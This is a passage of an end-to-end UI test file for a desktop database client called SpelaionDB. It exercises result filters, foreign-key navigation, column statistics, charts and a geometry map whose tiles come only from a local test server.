    await names.locator(ROWS, { hasText: "2 of 3 rows" }).waitFor();
    assert.equal(await matchMode.getByRole("button", { name: "Match any", exact: true }).getAttribute("aria-pressed"), "true");
    await shot("sdb-381-match-any");
    // Refresh reads the query again and filters the new rows as they were filtered: with
    // Match all the two conditions keep no row, and without Match case "ada" keeps both Adas,
    // so only "2 of 3 rows" says both were kept.
    {
      const refresh = names.locator(".result-tools").getByRole("button", { name: "Refresh", exact: true });
      const shown = await names.locator(".result-tab-item.active").getAttribute("data-result");
      await refresh.click();
      await page.waitForFunction(([old]) => {
        const active = document.querySelector(".tab-panel:not([hidden]) .result-tab-item.active");
        return active !== null && active.getAttribute("data-result") !== old;
      }, [shown]);
      await names.locator(ROWS, { hasText: "2 of 3 rows" }).waitFor();
      await page.waitForFunction(() => {
        const button = document.querySelector('.tab-panel:not([hidden]) .result-tools button[aria-label="Refresh"]');
        return button !== null && !button.disabled;
      });
      assert.equal(await matchMode.getByRole("button", { name: "Match any", exact: true }).getAttribute("aria-pressed"), "true");
      assert.ok(await bar.getByLabel("Match case").isChecked());
      await names.locator(ROWS, { hasText: "2 of 3 rows" }).waitFor();
    }
    await bar.getByRole("button", { name: "Reset filters" }).click();
    await bar.waitFor({ state: "detached" });
    await names.locator(ROWS, { hasText: "3 rows" }).waitFor();
    await page.keyboard.press("Control+w");
  }

  // Needs (e2e/steps.mjs): opens orders from Shop's Tables folder, which the windows step left expanded.
  step("foreign keys: open the referenced row, and the rows that point back to it", { needs: ["history: successes, error", "windows: a tab's results in their own window without running the query again, and a connection in its own window whose closing leaves the main window's sessions (SDB-30)"] });
  {
    const gridBox = () => settledBox(panel.locator(".grid-scroller"));
    await ordersNode.locator(".label").dblclick();
    await activeTabNamed("orders").waitFor();
    await range.filter({ hasText: "rows 1–500" }).waitFor();
    // The table's keys are known once the side panel offers its References tab.
    await referencesOffered(panel);
    // The first row's customer_id, as the grid has it.
    let box = await gridBox();
    let widths = (await panel.locator(".grid-scroller").getAttribute("data-column-widths")).split(",").map(Number);
    const customerCell = { x: box.x + 52 + widths[0] + 20, y: box.y + 34 + 12 };
    await page.mouse.click(customerCell.x, customerCell.y);
    const before = await page.evaluate(() => window.__copied.length);
    await page.keyboard.press("Control+c");
    const customerId = (await copied(before + 1)).trimEnd();
    assert.match(customerId, /^\d+$/);
    // The cell's menu follows the key; Ctrl+Enter does the same from the keyboard.
    await page.mouse.click(customerCell.x, customerCell.y, { button: "right" });
    const follow = panel.locator(".result-grid-menu").getByRole("menuitem", { name: /^Open referenced row in customer/ });
    await follow.waitFor();
    assert.match(await follow.innerText(), /Ctrl\+Enter/);
    await page.keyboard.press("Escape");
    await shot("sdb-11-key-links");
    // A click on the cell's link opens the referenced customer in a new table data tab.
    await page.mouse.click(box.x + 52 + widths[0] + widths[1] - 8 - 6, customerCell.y);
    await activeTabNamed("customer").waitFor();
    await range.filter({ hasText: "rows 1–1" }).waitFor();
    assert.equal(await panel.getByRole("textbox", { name: "WHERE" }).inputValue(), `id = ${customerId}`);
    await panel.locator(ROWS, { hasText: "1 row" }).waitFor();
    await shot("sdb-11-referenced-row");

    // Back the other way: the customer's orders in the references panel.
    await showSideView(panel, "References");
    const references = panel.getByRole("complementary", { name: "References of the row" });
    await references.waitFor();
    await references.getByRole("heading", { name: "Rows that point here" }).waitFor();
    const ordersKey = references.locator(".reference-key", { hasText: "orders" });
    await ordersKey.locator(".reference-rows li").first().waitFor();
    assert.match(await ordersKey.locator(".reference-columns").innerText(), /^customer_id → id$/);
    assert.match(await ordersKey.locator(".reference-rows li").first().innerText(), new RegExp(`customer_id: ${customerId}`));
    await shot("sdb-11-references-panel");
    await setTheme("dark", "dark");
    await ordersKey.locator(".reference-rows li").first().waitFor();
    await shot("sdb-11-references-panel-dark");
    await setTheme("light", "light");
    await ordersKey.locator(".reference-rows li").first().waitFor();
    // "Open rows" opens every order of this customer, filtered by the core.
    await ordersKey.getByRole("button", { name: "Open rows" }).click();
    await activeTabNamed("orders").waitFor();
    assert.equal(await panel.getByRole("textbox", { name: "WHERE" }).inputValue(), `customer_id = ${customerId}`);
    await panel.locator(ROWS, { hasText: /\d+ rows?/ }).waitFor();
    // And forward again from there, with the keyboard: Ctrl+Enter on customer_id.
    box = await gridBox();
    widths = (await panel.locator(".grid-scroller").getAttribute("data-column-widths")).split(",").map(Number);
    await page.mouse.click(box.x + 52 + widths[0] + 20, box.y + 34 + 12);
    await page.keyboard.press("Control+Enter");
    await activeTabNamed("customer").waitFor();
    assert.equal(await panel.getByRole("textbox", { name: "WHERE" }).inputValue(), `id = ${customerId}`);
    // Its page loaded (closing a tab that is still running asks first).
    await panel.locator(ROWS, { hasText: "1 row" }).waitFor();
    // The four tabs opened here, closed one at a time (closing is asynchronous).
    for (let i = 0; i < 4; i++) {
      const open = await page.locator(".tabbar .tab").count();
      await page.keyboard.press("Control+w");
      await page.waitForFunction((n) => document.querySelectorAll(".tabbar .tab").length === n - 1, open);
    }
    assert.equal(await page.locator(".tabbar .tab", { hasText: "customer" }).count(), 0);

    // A query of one table follows the same keys (SDB-93): the core matched its rows to orders.
    panel = await newQuery("Shop (SQLite)", "select * from orders where id = 1;");
    await run(panel);
    await panel.locator(ROWS, { hasText: "1 row" }).waitFor();
    await referencesOffered(panel);
    box = await gridBox();
    widths = (await panel.locator(".grid-scroller").getAttribute("data-column-widths")).split(",").map(Number);
    await page.mouse.click(box.x + 52 + widths[0] + 20, box.y + 34 + 12);
    await page.keyboard.press("Control+Enter");
    await activeTabNamed("customer").waitFor();
    assert.match(await panel.getByRole("textbox", { name: "WHERE" }).inputValue(), /^id = \d+$/);
    await panel.locator(ROWS, { hasText: "1 row" }).waitFor();
    // The customer's tab, then the query's.
    for (let i = 0; i < 2; i++) {
      const open = await page.locator(".tabbar .tab").count();
      await page.keyboard.press("Control+w");
      await page.waitForFunction((n) => document.querySelectorAll(".tabbar .tab").length === n - 1, open);
    }

    // The table details' References: the keys of other tables that point to customer.
    await customerNode.locator(".twisty").click();
    const customerChildren = customerNode.locator("xpath=..");
    const referencesFolder = customerChildren.getByRole("button", { name: "Expand or collapse References", exact: true });
    await referencesFolder.waitFor();
    assert.equal(await referencesFolder.locator(".muted").innerText(), "1");
    await referencesFolder.dblclick();
    const referencesTab = page.getByRole("region", { name: "References of customer" });
    await referencesTab.waitFor();
    await referencesTab.getByRole("cell", { name: "main.orders" }).waitFor();
    await shot("sdb-11-references-tab");
    await page.keyboard.press("Control+w");
    await referencesTab.waitFor({ state: "detached" });
    await customerNode.locator(".twisty").click();
  }

  // Needs (e2e/steps.mjs): opens customer from Shop's Tables folder, which the windows step left expanded.
  step("selection numbers and column statistics", { needs: ["foreign keys: open the re", "windows: a tab's results in their own window without running the query again, and a connection in its own window whose closing leaves the main window's sessions (SDB-30)"] });
  {
    await customerNode.locator(".label").dblclick();
    await activeTabNamed("customer").waitFor();
    await range.filter({ hasText: "rows 1–500" }).waitFor();
    let box = await settledBox(panel.locator(".grid-scroller"));
    const widths = (await panel.locator(".grid-scroller").getAttribute("data-column-widths")).split(",").map(Number);
    // The whole id column (Ctrl+Space): the core adds up 1 to 500.
    await page.mouse.click(box.x + 52 + 20, box.y + 34 + 12);
    await page.keyboard.press("Control+Space");
    await showSideView(panel, "Numbers");
    const calc = panel.getByRole("complementary", { name: "Selection numbers" });
    await calc.waitFor();
    const field = (name) => calc.locator(".reference-field", { has: page.locator("dt", { hasText: new RegExp(`^${name}$`) }) }).locator("dd");
    await field("Sum").filter({ hasText: /^125250$/ }).waitFor();
    assert.equal(await field("Count").innerText(), "500");
    assert.equal(await field("Distinct").innerText(), "500");
    assert.equal(await field("NULLs").innerText(), "0");
    assert.equal(await field("Average").innerText(), "250.5");
    assert.equal(await field("Median").innerText(), "250.5");
    assert.equal(await field("Minimum").innerText(), "1");
    assert.equal(await field("Maximum").innerText(), "500");
    await shot("sdb-12-calc-panel");
    // Names are not numbers: no sum, but their minimum, maximum and counts.
    await page.mouse.click(box.x + 52 + widths[0] + 20, box.y + 34 + 12);
    await page.keyboard.press("Control+Space");
    await calc.getByText("No numbers in the selection.").waitFor();
    assert.equal(await field("Count").innerText(), "500");
    await setTheme("dark", "dark");
    await calc.getByText("No numbers in the selection.").waitFor();
    await shot("sdb-12-calc-panel-dark");
    await setTheme("light", "light");
    await calc.getByRole("button", { name: "Close selection numbers (Esc)" }).click();
    await calc.waitFor({ state: "detached" });

    // The country column's statistics, counted by the server with read-only queries.
    box = await panel.locator(".grid-scroller").boundingBox();
    const countryX = box.x + 52 + widths[0] + widths[1] + widths[2] + 20;
    await page.mouse.click(countryX, box.y + 18, { button: "right" });
    await panel.locator(".result-grid-menu").getByRole("menuitem", { name: "Column statistics" }).click();
    const stats = page.getByRole("dialog", { name: "Statistics of country" });
    await stats.waitFor();
    await stats.locator(".column-stats-top li").first().waitFor();
    await stats.getByText("Read-only queries on the whole table, in a separate session.").waitFor();
    const statField = (name) => stats.locator(".reference-field", { has: page.locator("dt", { hasText: new RegExp(`^${name}$`) }) }).locator("dd");
    assert.equal(await statField("Rows").innerText(), "500");
    assert.equal(await statField("NULLs").innerText(), "0");
    assert.match(await statField("Distinct").innerText(), /^\d+$/);
    assert.equal(await stats.locator(".column-stats-sampled").count(), 0);
    await shot("sdb-12-column-stats");
    // Every statement shown is a SELECT.
    await stats.locator(".column-stats-sql summary").click();
    const statements = (await stats.locator(".column-stats-sql pre").innerText()).split(/;\n\n/);
    assert.equal(statements.length, 5);
    for (const sql of statements) assert.match(sql, /^SELECT /);
    // A most frequent value filters the table by it, with the core's condition.
    const first = stats.locator(".column-stats-value").first();
    const value = await first.locator(".column-stats-text").innerText();
    const count = Number((await first.locator(".column-stats-count").innerText()).replace(/\D/g, ""));
    await first.click();
    await stats.waitFor({ state: "detached" });
    await page.waitForFunction(([input, v]) => input.value === `country = '${v}'`, [await panel.locator('input[aria-label="WHERE"]').elementHandle(), value]);
    await range.filter({ hasText: `rows 1–${count}` }).waitFor();
    await page.keyboard.press("Control+w");
    await activeTabNamed("customer").waitFor({ state: "detached" });
  }

  // Needs (e2e/steps.mjs): on a Shop query tab, opened if none is active.
  step("charts from a result: points prepared by the core, bar, line and pie, saved as PNG and SVG", { needs: ["foreign keys: open the re", "SQLite: aggregation"] });
  {
    await shopQueryTab();
    await replaceQuery(panel, "select c.country, count(*) as orders, round(sum(o.total), 2) as revenue from orders o join customer c on c.id = o.customer_id group by c.country order by revenue desc;");
    await run(panel);
    await panel.locator(ROWS, { hasText: "6 rows" }).waitFor();
    await panel.getByRole("button", { name: "Show as chart" }).click();
    const chart = panel.locator(".result-chart");
    const note = chart.locator(".chart-note");
    const svg = chart.locator("svg.chart-svg");
    // The first text column is X and the first number the values: one bar per row.
    await note.filter({ hasText: "6 rows, one point each." }).waitFor();
    // The pressed chart toggle is a pressed toggle, not a result tab (SDB-523): no tab underline,
    // rounded on every corner, the accent's soft background.
    {
      const toggle = panel.getByRole("button", { name: "Show as grid" });
      assert.equal(await toggle.getAttribute("aria-pressed"), "true");
      const look = await toggle.evaluate((el) => {
        const style = getComputedStyle(el);
        const soft = getComputedStyle(document.documentElement).getPropertyValue("--accent-soft").trim();
        const probe = document.createElement("span");
        probe.style.background = soft;
        document.body.append(probe);
        const expected = getComputedStyle(probe).backgroundColor;
        probe.remove();
        return { shadow: style.boxShadow, bottomLeft: style.borderBottomLeftRadius, background: style.backgroundColor, expected };
      });
      assert.equal(look.shadow, "none", JSON.stringify(look));
      assert.notEqual(look.bottomLeft, "0px", JSON.stringify(look));
      assert.equal(look.background, look.expected, JSON.stringify(look));
      const toolbar = panel.locator(".result-tabs");
      await toolbar.screenshot({ path: join(shots, "sdb-523-chart-toggle-light.png") });
      await setTheme("dark", "dark");
      await toolbar.screenshot({ path: join(shots, "sdb-523-chart-toggle-dark.png") });
      await setTheme("light", "light");
    }
    assert.equal(await chart.getByRole("combobox", { name: "X axis" }).inputValue(), "0");
    await svg.locator(".chart-title", { hasText: "orders by country" }).waitFor();
    assert.equal(await svg.locator("rect").count(), 6);
    // A second series: a legend names both, each country gets two bars.
    await chart.getByRole("button", { name: /^Values/ }).click();
    await chart.getByRole("checkbox", { name: "revenue" }).check();
    await page.keyboard.press("Escape");
    await svg.locator(".chart-legend-text", { hasText: "revenue" }).waitFor();
    assert.equal(await svg.locator("rect").count(), 6 * 2 + 2);
    await chart.getByRole("checkbox", { name: "revenue" }).waitFor({ state: "detached" });
    await chart.getByRole("button", { name: /^Values/ }).click();
    await chart.getByRole("checkbox", { name: "orders" }).uncheck();
    await page.keyboard.press("Escape");
    await svg.locator(".chart-title", { hasText: "revenue by country" }).waitFor();
    // The title follows the settings at once, the points come from the core afterwards, and
    // new points clear the tooltip (ResultChart's `setHover(null)` on `points`): a key pressed
    // in between showed it and lost it (SDB-342). Wait for the one-series points: six bars and
    // no legend swatches, where the two-series chart had 6 × 2 + 2.
    await page.waitForFunction((el) => el.querySelectorAll("rect").length === 6, await svg.elementHandle());
    // The keyboard reaches every point: its tooltip names the country and its value.
    await svg.focus();
    await page.keyboard.press("Home");
    await chart.locator(".chart-tooltip .chart-tooltip-row", { hasText: "revenue" }).waitFor();
    await shot("sdb-29-bar-chart");
    await setTheme("dark", "dark");
    await shot("sdb-29-bar-chart-dark");
    await setTheme("light", "light");
    // Save image…: the core writes a real PNG, or an SVG with the theme's colors written in.
    const pngPath = join(tmpdir(), `spelaion-chart-${process.pid}.png`);
    const svgPath = join(tmpdir(), `spelaion-chart-${process.pid}.svg`);
    await page.evaluate((target) => (window.__spelaionSavePath = target), pngPath);
    await chart.getByRole("button", { name: "Save image…" }).click();
    await chart.getByText(`Saved spelaion-chart-${process.pid}.png`).waitFor();
    assert.deepEqual([...readFileSync(pngPath).subarray(0, 8)], [0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]);
    await page.evaluate((target) => (window.__spelaionSavePath = target), svgPath);
    await chart.getByRole("button", { name: "Save image…" }).click();
    await chart.getByText(`Saved spelaion-chart-${process.pid}.svg`).waitFor();
    const savedSvg = readFileSync(svgPath, "utf8");
    assert.match(savedSvg, /^<svg[^>]*xmlns="http:\/\/www.w3.org\/2000\/svg"/);
    assert.ok(savedSvg.includes("revenue by country"));
    assert.ok(!savedSvg.includes("var(--"), "the saved SVG carries colors, not the app's tokens");
    await page.evaluate(() => delete window.__spelaionSavePath);
    rmSync(pngPath, { force: true });
    rmSync(svgPath, { force: true });
    // A pie: one series, its largest slices.
    await chart.getByRole("radio", { name: "Pie" }).click();
    await svg.locator(".chart-slice").first().waitFor();
    assert.equal(await svg.locator(".chart-slice").count(), 6);
    await shot("sdb-29-pie-chart");
    // Back to the grid.
    await panel.getByRole("button", { name: "Show as grid" }).click();
    await chart.waitFor({ state: "detached" });

    // A line over 50,000 orders: grouped by day in the core, 280 points at most.
    await replaceQuery(panel, "select date(created) as day, round(total, 2) as total from orders order by day;");
    await run(panel);
    await panel.locator(ROWS, { hasText: "50,000 rows" }).waitFor();
    await panel.getByRole("button", { name: "Show as chart" }).click();
    await chart.getByRole("radio", { name: "Line" }).click();
    await note.filter({ hasText: /^50,000 rows combined into \d+ values of day \(sum of each\)\.$/ }).waitFor();
    assert.equal(await svg.locator("path.chart-line").count(), 1);
    await shot("sdb-29-line-chart");
    // A numeric X with 50,000 values: equal ranges, and the chart says so.
    await chart.getByRole("combobox", { name: "X axis" }).selectOption({ label: "total" });
    await note.filter({ hasText: "50,000 rows: total split into 2,000 equal ranges (sum of each)." }).waitFor();
    await chart.getByRole("combobox", { name: "Combine" }).selectOption("count");
    await note.filter({ hasText: "(count of each)" }).waitFor();
    await shot("sdb-29-line-chart-ranges");
    await panel.getByRole("button", { name: "Show as grid" }).click();

    // A paged query: only its loaded rows, said under the chart.
    await replaceQuery(panel, "select id, total from orders;");
    await run(panel);
    await panel.locator(ROWS, { hasText: "500 rows" }).waitFor();
    await panel.getByRole("button", { name: "Show as chart" }).click();
    await note.filter({ hasText: "Only the loaded rows: load every row to chart the whole result." }).waitFor();
    await panel.getByRole("button", { name: "Show as grid" }).click();
    await chart.waitFor({ state: "detached" });
  }

  // Needs (e2e/steps.mjs): on a Shop query tab, opened if none is active.
  step("geometry on a map: WKB read by the core, drawn with no network, tiles only from the user's server", { needs: ["foreign keys: open the re", "SQLite: aggregation"] });
  {
    await shopQueryTab();
    // Plain WKB blobs (little endian): what DuckDB's spatial and any blob of WKB give.
    const wkb = (type, write) => {
      const parts = [];
      const u32 = (n) => { const b = Buffer.alloc(4); b.writeUInt32LE(n); parts.push(b); };
      const f64 = (n) => { const b = Buffer.alloc(8); b.writeDoubleLE(n); parts.push(b); };
      parts.push(Buffer.from([1]));
      u32(type);
      write(u32, f64);
      return Buffer.concat(parts).toString("hex");
    };
    const points = (u32, f64, list) => { u32(list.length); for (const [x, y] of list) { f64(x); f64(y); } };
    const retiro = [[-3.6905, 40.4185], [-3.6765, 40.4185], [-3.6765, 40.4075], [-3.6905, 40.4075], [-3.6905, 40.4185]];
    const rows = [
      ["Retiro", wkb(3, (u32, f64) => { u32(1); points(u32, f64, retiro); })],
      ["Route", wkb(2, (u32, f64) => points(u32, f64, [[-3.7038, 40.4168], [-3.695, 40.4155], [-3.6883, 40.4066]]))],
      ["Sol", wkb(1, (_u32, f64) => { f64(-3.7038); f64(40.4168); })],
      ["Atocha", wkb(1, (_u32, f64) => { f64(-3.6907); f64(40.4066); })],
    ];
    const values = rows.map(([name, hex]) => `('${name}', x'${hex}')`).concat(["('Nowhere', NULL)"]).join(", ");
    // Every request the web view makes while the map has no tiles: none may leave this computer.
    const requests = [];
    const onRequest = (request) => requests.push(request.url());
    page.on("request", onRequest);
    await replaceQuery(panel, `select column1 as place, column2 as geom from (values ${values});`);
    await run(panel);
    await panel.locator(ROWS, { hasText: "5 rows" }).waitFor();
    const viewerToggle = panel.getByRole("button", { name: "Cell value panel" });
    if ((await viewerToggle.getAttribute("aria-pressed")) !== "true") await viewerToggle.click();
    const viewer = panel.getByRole("complementary", { name: "Cell value" });
    const box = await panel.locator(".grid-scroller").boundingBox();
    const widths = (await panel.locator(".grid-scroller").getAttribute("data-column-widths")).split(",").map(Number);
    await page.mouse.click(box.x + 52 + widths[0] + 20, box.y + 34 + 12);
    const mapHost = viewer.locator(".map-host");
    await mapHost.locator("path.map-area").waitFor();
    assert.equal(await viewer.getByRole("button", { name: "Map", exact: true }).getAttribute("aria-pressed"), "true");
    await viewer.getByText("Polygon · WKB · No SRID · read as longitude and latitude").waitFor();
    await viewer.getByText(/^Plain background: no map tiles are loaded\./).waitFor();
    assert.equal(await mapHost.locator(".map-tiles").count(), 0);
    await shot("sdb-60-map-value");

    // The whole column: four shapes, the NULL counted; a shape picks its row.
    await viewer.getByRole("button", { name: "Whole column" }).click();
    await viewer.getByText("4 shapes from 5 rows · 1 NULL · No SRID · read as longitude and latitude").waitFor();
    // Drawn once the map has its size.
    await mapHost.locator('.map-feature[data-feature="3"] path.map-point').waitFor({ state: "attached" });
    assert.equal(await mapHost.locator(".map-feature").count(), 4);
    const pointBox = async (i) => {
      const b = await mapHost.locator(`.map-feature[data-feature="${i}"] path.map-point`).boundingBox();
      return [b.x + b.width / 2, b.y + b.height / 2];
    };
    const [solX, solY] = await pointBox(2);
    await page.mouse.move(solX, solY);
    await mapHost.locator(".map-hover", { hasText: "Row 3" }).waitFor();
    await shot("sdb-60-map-column");
    await page.mouse.click(solX, solY);
    await viewer.locator(".cell-viewer-title", { hasText: "Row 3" }).waitFor();
    // Still the column's map, not read again.
    assert.equal(await mapHost.locator(".map-feature").count(), 4);
    // Keyboard zoom: the points move apart, and 0 fits them again.
    const spread = async () => { const [ax, ay] = await pointBox(2); const [bx, by] = await pointBox(3); return Math.hypot(ax - bx, ay - by); };
    // Measured only when the view is the automatic fit for the map's size and that size has
    // settled (the same over two frames): the map fits again when its size changes (SDB-280).
    const fittedToItsSize = async () =>
      page.waitForFunction((host) => {
        const key = `${host.clientWidth}x${host.clientHeight} ${host.dataset.size} ${host.dataset.fit}`;
        const settled = host.dataset.fit !== undefined && host.dataset.fit === host.dataset.size && host.__lastFitKey === key;
        host.__lastFitKey = key;
        return settled;
      }, await mapHost.elementHandle());
    await fittedToItsSize();
    const before = await spread();
    await mapHost.focus();
    await page.keyboard.press("+");
    await page.waitForFunction((host) => host.dataset.fit === undefined, await mapHost.elementHandle());
    // The zoom animates: read it once the spread is the same over two frames, not after a
    // fixed sleep (SDB-624).
    let zoomed = await spread();
    for (let i = 0; i < 100; i++) {
      await page.evaluate(() => new Promise((done) => requestAnimationFrame(() => requestAnimationFrame(done))));
      const next = await spread();
      const steady = Math.abs(next - zoomed) < 0.01;
      zoomed = next;
      if (steady) break;
    }
    assert.ok(zoomed > before * 1.3, `zooming in should spread the points: ${before} → ${zoomed}`);
    await page.keyboard.press("0");
    await fittedToItsSize();
    assert.ok(Math.abs((await spread()) - before) < 2, "0 fits the shapes again");
    await setTheme("dark", "dark");
    await mapHost.locator(".map-feature").first().waitFor();
    await shot("sdb-60-map-column-dark");
    await setTheme("light", "light");
    // The value itself is one click away.
    await viewer.getByRole("button", { name: "Value", exact: true }).click();
    await viewer.locator(".cell-viewer-hex").waitFor();
    await viewer.getByRole("button", { name: "Map", exact: true }).click();
    await mapHost.locator(".map-feature").first().waitFor();
    page.off("request", onRequest);
    const away = requests.filter((url) => /^https?:/.test(url) && !new URL(url).hostname.endsWith("localhost"));
    assert.deepEqual(away, [], "the map without tiles asks nothing of the network");

    // Tiles from a server of the user's own (here a local one), fetched by the core (ADR-085):
    // with its User-Agent and without a referrer. Never tile.openstreetmap.org.
    const tileRequests = [];
    let tileCacheControl = "no-store";
    const tileServer = createHttpServer((req, res) => {
      tileRequests.push({ url: req.url, referer: req.headers.referer ?? null, userAgent: req.headers["user-agent"] ?? "" });
      res.writeHead(200, { "Content-Type": "image/png", "Cache-Control": tileCacheControl });
      res.end(tilePng());
    });
    await new Promise((done) => tileServer.listen(0, "127.0.0.1", done));
    const tilePort = tileServer.address().port;
    try {
      await withSettings("map", async (settings) => {
        const tiles = settings.locator('input[name="mapTiles"]');
        assert.ok(await tiles.isDisabled(), "tiles need a server first");
        assert.equal(await tiles.isChecked(), false, "tiles are off by default");
        await settings.locator('input[name="tileName"]').fill("Local tiles");
        await settings.locator('input[name="tileUrl"]').fill(`http://127.0.0.1:${tilePort}/{z}/{x}/{y}.png`);
        await page.keyboard.press("Enter");
        await page.waitForFunction(() => document.querySelector('input[name="mapTiles"]')?.disabled === false);
        await settings.locator('input[name="tileAttribution"]').fill("Test tiles");
        await page.keyboard.press("Enter");
        // Until the core has the attribution (SDB-532): the next field's typing waits for the
        // save, as it does for a person, instead of racing it on a slow machine.
        await page.waitForFunction(async () => {
          const saved = await window.__TAURI_INTERNALS__.invoke("get_map_preferences");
          return saved.tileAttribution === "Test tiles";
        });
        // An address the core refuses is said, and the saved one stays.
        await settings.locator('input[name="tileUrl"]').fill("http://tiles.example.com/{z}/{x}/{y}.png");
        await page.keyboard.press("Enter");
        await settings.locator(".error", { hasText: "https://" }).waitFor();
        await settings.locator('input[name="tileUrl"]').fill(`http://127.0.0.1:${tilePort}/{z}/{x}/{y}.png`);
        await tiles.check();
        await page.waitForFunction(() => document.querySelector('input[name="mapTiles"]')?.checked && !document.querySelector('input[name="mapTiles"]').disabled);
        await shot("sdb-60-settings-map");
      });
      await mapHost.locator(".map-tiles img").first().waitFor();
      await page.waitForFunction(() => [...document.querySelectorAll(".map-tiles img")].some((img) => img.complete && img.naturalWidth === 256));
      await mapHost.locator(".map-attribution", { hasText: "Local tiles · Test tiles" }).waitFor();
      assert.ok(tileRequests.length > 0, "tiles were asked of the chosen server");
      for (const request of tileRequests) {
        assert.match(request.url, /^\/\d+\/\d+\/\d+\.png$/);
        assert.equal(request.referer, null, "tiles go without a referrer");
        assert.match(request.userAgent, /^SpelaionDB\/\d+\.\d+\.\d+ \(\+https:\/\/github\.com\/spelaion-dev\/spelaiondb\)$/, "the core's own User-Agent");
      }
      await shot("sdb-60-map-tiles");
      // Hidden for this map with its toggle: its attribution goes with its tiles.
      await mapHost.getByRole("button", { name: "Tiles" }).click();
      await mapHost.locator(".map-tiles").waitFor({ state: "detached" });
      assert.equal(await mapHost.locator(".map-attribution").count(), 0);

      // SDB-212: "Use OpenStreetMap" fills the server and turns tiles on. No map is open while
      // OpenStreetMap is the server, so nothing is asked of it: the address is then pointed at
      // the local server, keeping OpenStreetMap's name, attribution and its link.
      await viewerToggle.click();
      await viewer.waitFor({ state: "detached" });
      await withSettings("map", async (settings) => {
        await settings.getByRole("button", { name: "Use OpenStreetMap" }).click();
        await page.waitForFunction(() => document.querySelector('input[name="tileUrl"]')?.value === "https://tile.openstreetmap.org/{z}/{x}/{y}.png");
        assert.equal(await settings.locator('input[name="tileName"]').inputValue(), "OpenStreetMap");
        assert.equal(await settings.locator('input[name="tileAttribution"]').inputValue(), "© OpenStreetMap contributors");
        assert.equal(await settings.locator('input[name="tileAttributionUrl"]').inputValue(), "https://www.openstreetmap.org/copyright");
        assert.ok(await settings.locator('input[name="mapTiles"]').isChecked(), "choosing it turns tiles on");
        await settings.getByText(/^SpelaionDB fetches each tile itself/).waitFor();
        await shot("sdb-212-settings-openstreetmap");
        await settings.locator('input[name="tileUrl"]').fill(`http://127.0.0.1:${tilePort}/{z}/{x}/{y}.png`);
        await page.keyboard.press("Enter");
        await page.waitForFunction((port) => !document.querySelector(".settings-page input:disabled") && document.querySelector('input[name="tileUrl"]')?.value.includes(`:${port}/`), tilePort);
      });
      // Kept for an hour now: a map opened again asks nothing more for the same tiles.
      tileCacheControl = "max-age=3600";
      const openMap = async () => {
        await viewerToggle.click();
        await page.mouse.click(box.x + 52 + widths[0] + 20, box.y + 34 + 12);
        await mapHost.locator(".map-tiles img").first().waitFor();
        await page.waitForFunction(() => [...document.querySelectorAll(".map-tiles img")].some((img) => img.complete && img.naturalWidth === 256));
      };
      await openMap();
      const attribution = mapHost.locator(".map-attribution", { hasText: "OpenStreetMap · © OpenStreetMap contributors" });
      await attribution.waitFor();
      await attribution.getByRole("button", { name: "© OpenStreetMap contributors" }).waitFor();
      await shot("sdb-212-map-attribution");
      await setTheme("dark", "dark");
      await shot("sdb-212-map-attribution-dark");
      await setTheme("light", "light");
      await page.waitForTimeout(500);
      const asked = tileRequests.length;
      await viewerToggle.click();
      await viewer.waitFor({ state: "detached" });
      await openMap();
      await page.waitForTimeout(500);
      assert.equal(tileRequests.length, asked, "the tiles kept by the core are not asked again");
      await viewerToggle.click();
      await viewer.waitFor({ state: "detached" });

      // SDB-533: OpenStreetMap, once chosen, can be turned off again: unticked, it stays off
      // when the settings are read again from the core, and Remove takes the server away. A
      // window opened while it was on (a connection's own, SDB-30) follows the change: it used
      // to keep tiles on and save them on again with its next change.
      const storedMap = () => page.evaluate(() => window.__TAURI_INTERNALS__.invoke("get_map_preferences"));
      await withSettings("map", async (settings) => {
        await settings.getByRole("button", { name: "Use OpenStreetMap" }).click();
        await page.waitForFunction(() => document.querySelector('input[name="tileUrl"]')?.value === "https://tile.openstreetmap.org/{z}/{x}/{y}.png" && document.querySelector('input[name="mapTiles"]')?.checked);
        await page.waitForFunction(() => !document.querySelector(".settings-page input:disabled"));
      });
      assert.equal((await storedMap()).tiles, true, "choosing OpenStreetMap turns tiles on");
      const shopMenu = await connectionMenu("Shop (SQLite)");
      const [otherWindow] = await Promise.all([
        page.context().waitForEvent("page"),
        shopMenu.getByRole("menuitem", { name: "Open in a new window" }).click(),
      ]);
      const otherTiles = otherWindow.locator('input[name="mapTiles"]');
      const otherSettings = async (action) => {
        await otherWindow.locator(".activity-bar .settings-button").click();
        const dialog = otherWindow.locator(".settings-dialog");
        await dialog.locator(`.settings-nav button:nth-child(${CATEGORY.map})`).click();
        await otherTiles.waitFor();
        await action();
        await dialog.locator(".wizard-header button").click();
        await dialog.waitFor({ state: "detached" });
      };
      await otherSettings(async () => assert.ok(await otherTiles.isChecked(), "the other window starts with tiles on"));
      await withSettings("map", async (settings) => {
        await settings.locator('input[name="mapTiles"]').uncheck();
        await page.waitForFunction(() => document.querySelector('input[name="mapTiles"]')?.checked === false && !document.querySelector(".settings-page input:disabled"));
        assert.equal(await settings.locator(".error").count(), 0, "turning tiles off is accepted");
      });
      const osmOff = {
        tiles: false,
        tileName: "OpenStreetMap",
        tileUrl: "https://tile.openstreetmap.org/{z}/{x}/{y}.png",
        tileAttribution: "© OpenStreetMap contributors",
        tileAttributionUrl: "https://www.openstreetmap.org/copyright",
      };
      assert.deepEqual(await storedMap(), osmOff, "tiles stay off and the server is kept");
      // The other window shows them off too, and its next change keeps them off.
      await otherSettings(async () => {
        await otherWindow.waitForFunction(() => document.querySelector('input[name="mapTiles"]')?.checked === false);
        await otherWindow.locator('input[name="tileAttribution"]').fill("© OpenStreetMap contributors.");
        await otherWindow.keyboard.press("Enter");
        await otherWindow.waitForFunction(async () => (await window.__TAURI_INTERNALS__.invoke("get_map_preferences")).tileAttribution === "© OpenStreetMap contributors.", null, { polling: 100 });
      });
      assert.deepEqual(await storedMap(), { ...osmOff, tileAttribution: "© OpenStreetMap contributors." }, "a change in the other window does not turn tiles on again");
      // That window closes on its own command, with no SQL to ask about.
      await otherWindow.keyboard.press("Control+Shift+P");
      await otherWindow.getByRole("dialog", { name: "Command palette" }).getByRole("combobox").fill("close this window");
      await Promise.all([otherWindow.waitForEvent("close"), otherWindow.keyboard.press("Enter")]);
      await withSettings("map", async (settings) => {
        assert.equal(await settings.locator('input[name="mapTiles"]').isChecked(), false, "still off when the settings open again");
        assert.equal(await settings.locator('input[name="tileAttribution"]').inputValue(), "© OpenStreetMap contributors.", "the other window's change shows here");
